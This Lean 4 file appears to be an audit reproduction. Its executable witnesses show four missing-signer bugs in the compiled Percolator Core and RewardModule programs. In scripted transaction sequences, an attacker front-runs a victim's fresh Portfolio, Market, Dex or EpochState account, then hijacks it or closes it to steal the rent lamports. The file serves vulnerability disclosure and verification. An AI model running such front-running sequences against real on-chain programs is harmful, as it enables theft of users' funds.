import Percolator.Core.Abi.AdminAndOracle
import Percolator.Reward.Abi.Reward

/-!
# Repro.CoreFreshAccountHijack

Executable witnesses on REAL compiled `Percolator.Core.dispatch` and
`Percolator.RewardModule.dispatch`, proving that four fresh-account initializers omit `isSigner`
on the fresh program-owned account (exact analogue of fixed Issues `#36` and `#95`):

1. **Core Op 5 (`InitPortfolio`, `SimpleOpsDsl.lean:77,82`) — immediate 1-tx rent theft:**
   Victim allocates a 976-byte `Portfolio` (`magic = 0`, `lamports = 7_685_760`). Before Victim's
   init tx lands, Mallory calls `Op 5 InitPortfolio(dex, P, Mallory)` (`sg = [Mallory]`, `P` NOT a
   signer) followed immediately by `Op 19 CloseAccount(P, Mallory, MalloryDest)`. `P` is reaped
   (`accts P = none`) and Mallory steals all `7_685_760` rent lamports.
2. **Core Op 2 (`CreateMarket`, `InitOpsDsl.lean:27,178`) — hijack + rent theft:**
   Victim allocates a 464-byte `Market` (`magic = 0`, `lamports = 4_120_320`). Mallory calls
   `Op 2 CreateMarket(dex, M, mint, Mallory, maxStaleness = 1, ...)` with ZERO signers (`sg = []`),
   binding `M.oracleAuth := Mallory`. Two slots later Mallory calls `Op 14 StartWindDown(M)` ->
   `Op 16 ResolveMarket(dex, M)` -> `Op 19 CloseAccount(M, Mallory, MalloryDest)` (`sg = [Mallory]`),
   reaping `M` and stealing all `4_120_320` rent lamports.
3. **Core Op 0 (`InitDex`, `InitOpsDsl.lean:27,101`) — fresh `Dex` hijack:**
   Mallory front-runs Victim's pre-allocated `Dex` (`magic = 0`, `D` NOT in `sg`) with Mallory's
   chosen `quoteMint` and `allowFreeze = 1`.
4. **RewardModule Op 1 (`StartEpoch`, `RewardModule.lean:775-796`) — fresh `EpochState` hijack:**
   Mallory front-runs Victim's pre-allocated 112-byte `EpochState` (`magic = 0`, `sg = []`),
   binding it to Mallory's `RewardCfg` and permanently locking Victim's rent (no close op exists).
-/
namespace Repro.CoreFreshAccountHijack

open LeanSVM LeanSVM.Verify Percolator Percolator.Core Percolator.Core.Audit Percolator.Core.Abi
open Percolator.RewardModule Percolator.Reward.Audit Percolator.Reward.Abi

abbrev malloryKey  : Pubkey := ⟨0xdead, 0xbeef, 1, 2⟩
abbrev malloryDest : Pubkey := ⟨0xdead, 0xbeef, 3, 4⟩

/-- Materialize `Chain.accts` across tracked keys so multi-tx chains do not nest lazy `commitTx`
    closures. Preserves exact `accts` values for every key in `keys`. -/
def forceChain (c : Chain) (keys : List Pubkey) : Chain :=
  { WitnessAuto.mkChain c.slot (keys.filterMap fun k => c.accts k) with
    unixTimestamp := c.unixTimestamp }

def runCoreDirect (keys : List Pubkey) (c : Chain) (ms : List TxAccMeta) (sg : List Pubkey)
    (ix : ByteArray) : UInt64 × Chain :=
  match Percolator.Core.dispatch ACC_MEM_LO (serializeTx c ms sg ix abiVaultPid) with
  | .ok () post => (0, forceChain (commitTx c ms sg post) keys)
  | .err e _ => (e, c)

def runRewardDirect (keys : List Pubkey) (c : Chain) (ms : List TxAccMeta) (sg : List Pubkey)
    (ix : ByteArray) : UInt64 × Chain :=
  match Percolator.RewardModule.dispatch ACC_MEM_LO (serializeTx c ms sg ix rewPid) with
  | .ok () post => (0, forceChain (commitTx c ms sg post) keys)
  | .err e _ => (e, c)

/-! ### 1. Core Op 5 (`InitPortfolio`) + Op 19 (`CloseAccount`): Direct 1-Tx Rent Theft -/

def victimFreshPfl : ChainAcct :=
  ⟨abiWPflKey, abiVaultPid, 7_685_760, ⟨Array.replicate PflOff.size.toNat 0⟩, false⟩

def malloryDestAcct : ChainAcct :=
  ⟨malloryDest, systemProgId, 1_000_000, ⟨#[]⟩, false⟩

def op5Keys : List Pubkey := [abiDexKey, abiWPflKey, malloryKey, malloryDest]

def coreOp5RentTheftCheck : Bool :=
  let c0 := WitnessAuto.mkChain 10 [openDexAcct, victimFreshPfl, malloryDestAcct]
  -- Mallory initializes Victim's fresh Portfolio WITHOUT `abiWPflKey` signing!
  let (rc1, c1) := runCoreDirect op5Keys c0
    (initPortfolioMetas abiDexKey abiWPflKey malloryKey) [malloryKey] initPortfolioIx
  -- Immediately closes it and drains 100% of Victim's 7_685_760 rent lamports to Mallory!
  let (rc2, c2) := runCoreDirect op5Keys c1
    (closeAccountMetas abiWPflKey malloryKey malloryDest) [malloryKey] closeAccountIx
  match c2.accts abiWPflKey, c2.accts malloryDest with
  | none, some m => rc1 == 0 && rc2 == 0 && m.lamports == 8_685_760
  | _, _ => false

#eval
  let c0 := WitnessAuto.mkChain 10 [openDexAcct, victimFreshPfl, malloryDestAcct]
  let (rc1, c1) := runCoreDirect op5Keys c0
    (initPortfolioMetas abiDexKey abiWPflKey malloryKey) [malloryKey] initPortfolioIx
  let (rc2, c2) := runCoreDirect op5Keys c1
    (closeAccountMetas abiWPflKey malloryKey malloryDest) [malloryKey] closeAccountIx
  s!"Core Op 5 + Op 19: rc1={rc1}, rc2={rc2}, pflReaped={(c2.accts abiWPflKey).isNone}, malloryLam={(c2.acctOrEmpty malloryDest).lamports}"

#guard coreOp5RentTheftCheck

/-! ### 2. Core Op 2 (`CreateMarket`) -> Op 14 -> Op 16 -> Op 19: Hijack + Rent Theft -/

def victimFreshMkt : ChainAcct :=
  ⟨abiWMktKey, abiVaultPid, 4_120_320, ⟨Array.replicate Market.size.toNat 0⟩, false⟩

def malloryCreateMktIx : ByteArray :=
  -- `maxStaleness = 1` so Mallory can trigger WindDown after just 2 slots!
  createMarketIx 1_000_000 2000 1000 100 0 100 1_000_000 1 1000

def op2Keys : List Pubkey := [abiDexKey, abiWMktKey, abiWMintKey, malloryKey, malloryDest]

def coreOp2HijackAndRentTheftCheck : Bool :=
  let c0 := WitnessAuto.mkChain 10 [openDexAcct, victimFreshMkt, abiMintAcct, malloryDestAcct]
  -- Step 1: Op 2 CreateMarket with ZERO signers (`sg = []`) binds `oracleAuth := malloryKey`!
  let (rc1, c1) := runCoreDirect op2Keys c0
    (createMarketMetas abiDexKey abiWMktKey abiWMintKey malloryKey) [] malloryCreateMktIx
  -- Step 2: At slot 12 (`12 - 10 = 2 > maxStaleness = 1`), Op 14 StartWindDown (`sg = []`).
  let c12 := { c1 with slot := 12 }
  let (rc2, c2) := runCoreDirect op2Keys c12 [⟨abiWMktKey, true⟩] [] ⟨#[IxOp.startWindDown]⟩
  -- Step 3: Op 16 ResolveMarket (`sg = []`).
  let (rc3, c3) := runCoreDirect op2Keys c2 [⟨abiDexKey, true⟩, ⟨abiWMktKey, true⟩]
    [] ⟨#[IxOp.resolveMarket]⟩
  -- Step 4: Op 19 CloseAccount (`sg = [malloryKey]`) drains all 4_120_320 rent lamports to Mallory!
  let (rc4, c4) := runCoreDirect op2Keys c3
    (closeAccountMetas abiWMktKey malloryKey malloryDest) [malloryKey] closeAccountIx
  match c1.accts abiWMktKey, c4.accts abiWMktKey, c4.accts malloryDest with
  | some m1, none, some mal =>
    rc1 == 0 && (Market.readBytes m1.data).oracleAuth == malloryKey &&
      rc2 == 0 && rc3 == 0 && rc4 == 0 && mal.lamports == 5_120_320
  | _, _, _ => false

#eval
  let c0 := WitnessAuto.mkChain 10 [openDexAcct, victimFreshMkt, abiMintAcct, malloryDestAcct]
  let (rc1, c1) := runCoreDirect op2Keys c0
    (createMarketMetas abiDexKey abiWMktKey abiWMintKey malloryKey) [] malloryCreateMktIx
  let c12 := { c1 with slot := 12 }
  let (rc2, c2) := runCoreDirect op2Keys c12 [⟨abiWMktKey, true⟩] [] ⟨#[IxOp.startWindDown]⟩
  let (rc3, c3) := runCoreDirect op2Keys c2 [⟨abiDexKey, true⟩, ⟨abiWMktKey, true⟩]
    [] ⟨#[IxOp.resolveMarket]⟩
  let (rc4, c4) := runCoreDirect op2Keys c3
    (closeAccountMetas abiWMktKey malloryKey malloryDest) [malloryKey] closeAccountIx
  s!"Core Op 2 -> 14 -> 16 -> 19: rc=({rc1},{rc2},{rc3},{rc4}), mktReaped={(c4.accts abiWMktKey).isNone}, malloryLam={(c4.acctOrEmpty malloryDest).lamports}"

#guard coreOp2HijackAndRentTheftCheck

/-! ### 3. Core Op 0 (`InitDex`): Fresh `Dex` Hijack Without `dex` Signature -/

def op0Keys : List Pubkey := [abiDexKey, abiWOwnerKey, abiWMintKey, abiVaultKey]

def coreOp0FreshDexHijackCheck : Bool :=
  let c0 := WitnessAuto.mkChain 1 [freshDexAcct, initAdminAcct, abiMintAcct]
  let ms := initDexMetas abiDexKey abiWOwnerKey abiWMintKey abiVaultKey splTokenProgId systemProgId
  -- `abiDexKey` is NOT in `sg` (`sg = [abiWOwnerKey]` only), yet Op 0 initializes Victim's `Dex`
  -- with attacker's `allowFreeze = 1`!
  let (rc, c1) := runCoreDirect op0Keys c0 ms [abiWOwnerKey] (initDexIx 255 6 1 2_039_280)
  match c1.accts abiDexKey with
  | some d =>
    let r := Dex.readBytes d.data
    rc == 0 && r.magic == MAGIC_DEX && r.allowFreeze == 1
  | none => false

#eval
  let c0 := WitnessAuto.mkChain 1 [freshDexAcct, initAdminAcct, abiMintAcct]
  let ms := initDexMetas abiDexKey abiWOwnerKey abiWMintKey abiVaultKey splTokenProgId systemProgId
  let (rc, c1) := runCoreDirect op0Keys c0 ms [abiWOwnerKey] (initDexIx 255 6 1 2_039_280)
  let r := Dex.readBytes (c1.acctOrEmpty abiDexKey).data
  s!"Core Op 0: rc={rc}, magic={r.magic}, allowFreeze={r.allowFreeze}"

#guard coreOp0FreshDexHijackCheck

/-! ### 4. RewardModule Op 1 (`StartEpoch`): Fresh `EpochState` Hijack With Zero Signers -/

def rewKeys : List Pubkey := startEpochMetasAbi.map (·.key)

def rewardOp1FreshEpochHijackCheck : Bool :=
  let c0 := WitnessAuto.mkChain 50 (startEpochDustAccts 0)
  -- `sg = []` (`rewEpochKey` does NOT sign), yet Op 1 binds Victim's fresh `EpochState`
  -- permanently to `rewCfgKey`!
  let (rc, c1) := runRewardDirect rewKeys c0 startEpochMetasAbi [] startEpochIx
  match c1.accts rewEpochKey with
  | some ep =>
    rc == 0 && epMagic ep.data == MAGIC_EPOCH && epCfg ep.data == rewCfgKey
  | none => false

#eval
  let c0 := WitnessAuto.mkChain 50 (startEpochDustAccts 0)
  let (rc, c1) := runRewardDirect rewKeys c0 startEpochMetasAbi [] startEpochIx
  let ep := (c1.acctOrEmpty rewEpochKey).data
  s!"Reward Op 1: rc={rc}, magic={epMagic ep}, cfgBound={epCfg ep == rewCfgKey}"

#guard rewardOp1FreshEpochHijackCheck

end Repro.CoreFreshAccountHijack
